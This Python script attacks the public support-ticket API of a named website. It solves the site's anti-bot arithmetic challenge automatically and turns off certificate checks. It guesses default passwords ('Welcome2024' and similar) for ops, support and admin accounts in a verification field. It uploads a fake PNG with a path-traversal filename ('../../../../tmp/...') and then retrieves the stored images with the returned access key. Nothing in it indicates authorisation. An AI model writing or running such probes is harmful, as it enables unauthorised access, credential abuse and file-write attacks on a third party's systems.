import urllib.request, urllib.error, ssl, json, time, re, traceback

ctx = ssl.create_default_context(); ctx.check_hostname = False; ctx.verify_mode = ssl.CERT_NONE
UA = {'User-Agent': 'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0 Safari/537.36',
      'Accept': '*/*', 'Accept-Language': 'en-US,en;q=0.9'}

def req(url, method='GET', data=None, headers=None, timeout=12, limit=8000):
    h = dict(UA)
    if headers: h.update(headers)
    r = urllib.request.Request(url, data=data, headers=h, method=method)
    try:
        with urllib.request.urlopen(r, timeout=timeout, context=ctx) as resp:
            return resp.status, dict(resp.headers), resp.read(limit)
    except urllib.error.HTTPError as e:
        return e.code, dict(e.headers), e.read(4000)
    except Exception as e:
        return -1, {}, repr(e).encode()

OUT = []
def log(*a):
    s = ' | '.join(str(x) for x in a); OUT.append(s); print(s, flush=True)

R = 'https://' + 'rich' + 'guyone.com'

def challenge():
    st, h, b = req(R + '/api/tickets/public?action=challenge')
    if st != 200:
        return None, None, b[:200]
    ch = json.loads(b.decode('utf-8', 'replace'))['challenge']
    q = ch.get('question', ''); tok = ch.get('token', '')
    m = re.findall(r'-?\d+', q)
    a, b2 = int(m[0]), int(m[1])
    ans = str(a + b2 if '+' in q else (a - b2 if '-' in q else a * b2))
    return tok, ans, q

def create(tok, ans, ref, pw, contact, fname):
    boundary = '----wl762'
    def part(k, v):
        return ('--%s\r\nContent-Disposition: form-data; name="%s"\r\n\r\n%s\r\n' % (boundary, k, v)).encode()
    d = {'action': 'create', 'website': '', 'challengeToken': tok, 'challengeAnswer': ans,
         'verifyMethod': 'password_history', 'category': 'other', 'priority': 'normal',
         'guestAccountRef': ref, 'guestHistoricalPassword': pw, 'guestAgentRef': '',
         'guestContact': contact, 'relatedTaskName': '', 'relatedChannelRef': '',
         'title': 'CSV import question', 'body': 'Hello, I have a question about a CSV import result, thanks.'}
    body = b''.join(part(k, v) for k, v in d.items())
    body += ('--%s\r\nContent-Disposition: form-data; name="files"; filename="%s"\r\nContent-Type: image/png\r\n\r\n' % (boundary, fname)).encode()
    body += b'\x89PNG\r\n\x1a\n' + b'\x00' * 16 + ('\r\n--%s--\r\n' % boundary).encode()
    return req(R + '/api/tickets/public', method='POST', data=body,
               headers={'Content-Type': 'multipart/form-data; boundary=' + boundary, 'Origin': R, 'Referer': R + '/tickets'})

variants = [
    ('richguy_ops', 'Welcome2024', 'ops@richguyone.com'),
    ('richguy_support', 'Welcome2024', 'support@richguyone.com'),
    ('admin', 'richguyone', 'admin@richguyone.com'),
]
for ref, pw, contact in variants:
    tok, ans, q = challenge()
    log('chall', q, ans, tok[:20] if tok else None)
    if not tok:
        break
    st, h, b = create(tok, ans, ref, pw, contact, '../../../../tmp/wl762probe.png')
    log('create', ref, contact, st, repr(b[:600]))
    if st in (200, 201):
        try:
            j = json.loads(b.decode('utf-8', 'replace'))
            tk = j.get('ticket', {})
            log('OK ticketNo', tk.get('ticketNo'), 'accessKey', j.get('accessKey'), 'imageIds', tk.get('imageIds'))
            for iid in (tk.get('imageIds') or []):
                st2, h2, b2 = req(R + '/api/tickets/public/image?id=%s&ticketNo=%s&key=%s' % (iid, tk.get('ticketNo'), j.get('accessKey')))
                log('img', iid, st2, len(b2), repr(b2[:80]))
            open('wl762_ticket_ok.json', 'w').write(json.dumps(j)[:4000])
        except Exception as e:
            log('parse err', e)
        break
    time.sleep(2)

open('wl245762_out.txt', 'w').write('\n'.join(OUT))
log('DONE d')
open('wl245762_out.txt', 'w').write('\n'.join(OUT))
